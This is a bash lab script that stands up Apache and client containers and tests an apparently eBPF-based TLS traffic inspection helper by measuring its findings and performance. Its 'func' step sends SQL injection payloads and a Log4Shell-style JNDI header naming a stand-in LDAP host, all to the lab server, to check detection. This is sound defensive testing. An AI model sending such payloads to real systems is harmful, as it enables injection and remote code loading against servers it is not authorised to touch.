#!/bin/bash
# ARM64 Apache lab on the DGX (own podman instance /srv/tyrosd only; no --privileged, no --pid=host, no foreign containers)
# The helper runs INSIDE the Apache container. usage on the DGX (sources in /srv/tyrosd/src-tlsa, binary in volume tlsa-target):
#   tls-dgx-apache.sh up [event|worker|prefork] | func [env] | perf <apr|syscall|none> | down
export PATH=/srv/tyrosd/bin:$PATH
S=/srv/tyrosd/src-tlsa/agent/crates/tls/lab
BIN=/t/release/tyrosecd
NET="--network tlsd-net"
CL="docker run --rm $NET --add-host web:10.99.55.20 tlsd-client"
CAPS="--cap-add SYS_ADMIN --cap-add BPF --cap-add PERFMON --cap-add SYS_RESOURCE --security-opt seccomp=unconfined --security-opt apparmor=unconfined"
case "$1" in
up)
  MPM=${2:-event}
  docker network exists tlsd-net 2>/dev/null || docker network create --internal --subnet 10.99.55.0/24 tlsd-net >/dev/null
  (cd $S && docker build -q --network=host --memory 3g -t tlsd-apache-$MPM --build-arg MPM=$MPM -f Dockerfile.apache . && docker image exists tlsd-client || docker build -q --network=host --memory 3g -t tlsd-client -f Dockerfile.client .)
  docker rm -f ta24 >/dev/null 2>&1
  docker run -d --name ta24 $NET --ip 10.99.55.20 $CAPS --memory 2g --cpus 4 -v /sys/kernel/btf:/sys/kernel/btf:ro -v tlsa-target:/t:ro tlsd-apache-$MPM >/dev/null
  sleep 3; $CL curl -sk --http1.1 https://web/ ; docker exec ta24 sh -c "apache2 -v | head -1; openssl version; uname -m"
  ;;
func)
  docker exec ta24 sh -c "rm -f /tmp/h.out; $2 nohup $BIN tls helper --secs 30 > /tmp/h.out 2>&1 &"; sleep 4
  $CL bash -c '
    U=https://web
    for i in 1 2 3; do curl -sk --http1.1 -X POST -d "q=1 union select 1,2,3-- -&n=$i" $U/post -o /dev/null; done
    curl -sk --http1.1 -H "X-Forwarded-For: 203.0.113.9" -X POST -d "q=3 union select 4,5" $U/post -o /dev/null
    curl -sk --http2 -X POST -d "q=4 union select 6,7" $U/h2post -o /dev/null
    curl -sk --http2 -H "X-Test: \${jndi:ldap://h2.example/x}" $U/h2h -o /dev/null
    for i in 1 2 3 4 5 6; do curl -sk --http1.1 -X POST -d "q=5 union select $i,2" $U/post -o /dev/null; done
    echo clients-done'
  sleep 28; docker exec ta24 sh -c 'grep -c "\"t\":\"finding\"" /tmp/h.out; grep "\"t\":\"finding\"" /tmp/h.out | grep -o "\"ip\":\"[^\"]*\"" | sort | uniq -c; grep "\"t\":\"stats\"" /tmp/h.out | tail -1 | grep -o "\"apr_ok\":[0-9]*\|\"apr_bad\":[0-9]*\|\"fd_miss\":[0-9]*\|\"syscall_fallback\":[a-z]*\|\"tls_events\":[0-9]*\|\"tls_conns_h2\":[0-9]*\|\"tls_reqs_parsed\":[0-9]*" | tr "\n" " "'
  ;;
perf)
  M=$2; E=""; [ "$M" = syscall ] && E="env TYROSD_TLS_FORCE_SYSCALL=1"
  if [ "$M" != none ]; then docker exec ta24 sh -c "rm -f /tmp/h.out; $E nohup $BIN tls helper --secs 40 > /tmp/h.out 2>&1 &"; sleep 4; fi
  ( $CL hey -z 15s -c 8 -q 50 https://web/ >/dev/null 2>&1 ) &
  sleep 2
  echo "mode=$M $(docker run --rm --cpus 1 -v $S/sysbench.c:/sb.c:ro tlsa-dev sh -c 'clang -O1 -o /sb /sb.c && /sb 3000000' 2>&1)"
  wait
  [ "$M" != none ] && { docker exec ta24 pkill -f "tls helper"; sleep 2; }
  ;;
down)
  docker rm -f ta24 >/dev/null 2>&1
  ;;
esac
